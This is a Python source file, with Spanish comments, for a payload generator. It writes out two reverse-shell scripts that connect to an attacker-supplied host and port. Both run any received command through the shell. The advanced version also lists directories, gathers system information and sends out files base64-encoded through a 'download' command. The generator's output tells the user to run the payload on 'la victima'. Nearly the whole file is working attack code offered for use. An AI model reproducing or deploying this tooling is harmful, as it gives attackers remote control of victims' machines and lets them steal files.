import os
import sys
import subprocess
import base64

class PayloadGenerator:
    def __init__(self):
        self.payloads_dir = "generated_payloads"
        # Crear directorio para los payloads si no existe
        if not os.path.exists(self.payloads_dir):
            os.makedirs(self.payloads_dir)

    def revershell_python(self, lhost, lport, output_name='payload_simple.py'):
        # Genera una reverse shell en python
        codigo = f"""
import socket
import subprocess
import sys
import os

def reverse_shell():
    LHOST = "{lhost}"
    LPORT = {lport}
    
    try:
        s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        s.connect((LHOST, LPORT))
        
        hostname = os.getenv('COMPUTERNAME', 'Windows')
        s.send(f"\\n[+] Shell conectada desde {{hostname}}\\n> ".encode())
        
        while True:
            cmd = s.recv(1024).decode('utf-8', errors='ignore')
            
            if cmd.lower() == 'exit':
                break
            
            if not cmd.strip():
                s.send(b"> ")
                continue
            
            try:
                output = subprocess.run(cmd, shell=True,
                                      capture_output=True,
                                      text=True,
                                      timeout=30)
                result = output.stdout + output.stderr
                if not result:
                    result = "Comando ejecutado.\\n"
            except subprocess.TimeoutExpired:
                result = "Comando timeout (30s)\\n"
            except Exception as e:
                result = f"Error: {{e}}\\n"
            
            s.send(result.encode('utf-8') + b"> ")
            
    except Exception as e:
        pass
    finally:
        try:
            s.close()
        except:
            pass

if __name__ == "__main__":
    reverse_shell()
"""
        filepath = os.path.join(self.payloads_dir, output_name)
        with open(filepath, 'w') as f:
            f.write(codigo)
        
        if os.name == 'posix':
            os.chmod(filepath, 0o755)
        return filepath

    def reverse_shell_avanzada(self, lhost, lport):
        """Genera un payload con navegacion y descarga de archivos"""
        try:
            payload = '''import socket
import subprocess
import os
import base64
import platform
import sys

def reverse_shell():
    LHOST = "''' + lhost + '''"
    LPORT = ''' + str(lport) + '''

    try:
        s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        s.connect((LHOST, LPORT))

        # Enviar prompt inicial
        s.send(f"\\n[+] Conectado desde {os.getcwd()}\\n$ ".encode())

        while True:
            # Recibir comando
            cmd = s.recv(4096).decode()

            # Limpieza exhaustiva
            cmd = cmd.strip()
            cmd = cmd.replace('\\r', '').replace('\\n', '')
            cmd = cmd.replace('\\x00', '').replace('\\t', '')
            cmd = cmd.strip()

            # DEBUG: Descomentar para debug
            # print(f"DEBUG: Comando recibido: '{repr(cmd)}'")

            if cmd == 'exit':
                break

            if not cmd:
                s.send(b"$ ")
                continue

            result = ""

            # Procesar comandos
            if cmd.startswith('cd '):
                try:
                    new_dir = cmd[3:].strip()
                    os.chdir(new_dir)
                    result = os.getcwd()
                except Exception as e:
                    result = f"Error: {e}"

            elif cmd == 'pwd':
                result = os.getcwd()

            elif cmd in ['ls', 'dir']:
                try:
                    files = os.listdir('.')
                    result = ""
                    for f in sorted(files):
                        if os.path.isdir(f):
                            result += f"[DIR]  {f}/\\n"
                        else:
                            try:
                                size = os.path.getsize(f)
                                result += f"[FILE] {f} ({size} bytes)\\n"
                            except:
                                result += f"[FILE] {f}\\n"
                    if not result:
                        result = "Directorio vacio"
                except Exception as e:
                    result = f"Error: {e}"

            elif cmd.startswith('ls ') or cmd.startswith('dir '):
                try:
                    path = cmd[3:].strip() if cmd.startswith('ls ') else cmd[4:].strip()
                    if os.path.exists(path):
                        files = os.listdir(path)
                        result = ""
                        for f in sorted(files):
                            full_path = os.path.join(path, f)
                            if os.path.isdir(full_path):
                                result += f"[DIR]  {f}/\\n"
                            else:
                                try:
                                    size = os.path.getsize(full_path)
                                    result += f"[FILE] {f} ({size} bytes)\\n"
                                except:
                                    result += f"[FILE] {f}\\n"
                        if not result:
                            result = "Directorio vacio"
                    else:
                        result = f"Error: {path} no existe"
                except Exception as e:
                    result = f"Error: {e}"

            elif cmd in ['cls', 'clear']:
                os.system('cls' if platform.system() == 'Windows' else 'clear')
                result = "[+] Pantalla limpiada"

            elif cmd.startswith('download '):
                file_path = cmd[9:].strip()
                try:
                    if not os.path.exists(file_path):
                        result = f"[-] {file_path} no existe"
                    elif os.path.isdir(file_path):
                        result = f"[-] {file_path} es un directorio"
                    else:
                        with open(file_path, 'rb') as f:
                            encoded = base64.b64encode(f.read()).decode()
                        result = f"FILE:{os.path.basename(file_path)}\\n{encoded}"
                except Exception as e:
                    result = f"Error: {e}"

            elif cmd == 'sysinfo':
                result = f"""
    INFORMACION DEL SISTEMA
    Hostname:      {os.getenv('COMPUTERNAME', os.getenv('HOSTNAME', 'Unknown'))}
    Usuario:       {os.getenv('USERNAME', os.getenv('USER', 'Unknown'))}
    Sistema:       {platform.system()} {platform.release()}
    Version:       {platform.version()}
    Arquitectura:  {platform.machine()}
    Procesador:    {platform.processor()}
    Directorio:    {os.getcwd()}
    Python:        {sys.version.split()[0]}
    """

            elif cmd == 'help':
                result = """
    COMANDOS DISPONIBLES
    pwd              - Directorio actual
    ls / dir         - Listar archivos
    ls <ruta>        - Listar archivos en ruta
    dir <ruta>       - Listar archivos en ruta
    cd <dir>         - Cambiar directorio
    cls / clear      - Limpiar pantalla
    sysinfo          - Informacion del sistema
    download <file>  - Descargar archivo
    help             - Mostrar ayuda
    exit             - Cerrar conexion
    """

            else:
                try:
                    output = subprocess.run(cmd, shell=True,
                                          capture_output=True,
                                          text=True,
                                          timeout=30)
                    result = output.stdout + output.stderr
                    if not result:
                        result = "Comando ejecutado."
                except subprocess.TimeoutExpired:
                    result = "Error: Timeout (30s)"
                except Exception as e:
                    result = f"Error: {e}"

            # Enviar resultado
            s.send(result.encode('utf-8') + b"\\n$ ")

    except Exception as e:
        print(f"Error: {e}")
    finally:
        try:
            s.close()
        except:
            pass

if __name__ == "__main__":
    reverse_shell()
'''

            # Guardar el payload en el directorio
            filename = os.path.join(self.payloads_dir, f"payload_{lhost}_{lport}.py")
            with open(filename, 'w', encoding='utf-8') as f:
                f.write(payload)

            print(f"\n[+] Payload generado: {filename}")
            print(f"[+] Para ejecutar en la victima: python3 {filename}")
            print(f"[+] LHOST: {lhost}, LPORT: {lport}")

            return filename

        except Exception as e:
            print(f"[-] Error generando payload: {e}")
            return None